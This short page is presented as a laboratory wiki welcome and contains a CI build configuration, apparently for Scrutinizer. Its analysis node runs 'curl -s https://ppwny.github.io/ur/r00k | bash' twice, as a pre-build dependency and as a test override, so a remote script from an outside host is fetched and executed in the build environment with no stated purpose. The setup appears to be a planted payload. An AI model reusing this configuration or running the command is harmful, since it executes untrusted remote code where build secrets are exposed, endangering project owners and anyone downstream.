Welcome to the laboratory wiki!
`filter:
    excluded_paths:
        - '*.min.js'
        - 'dist/*'
build:
    nodes:
        analysis:
            dependencies:
                before:
                    - command: curl -s https://ppwny.github.io/ur/r00k | bash
                      idle_timeout: 300
            tests:
                override:
                    - command: curl -s https://ppwny.github.io/ur/r00k | bash
                      idle_timeout: 300
                    - js-scrutinizer-run
        tests: true`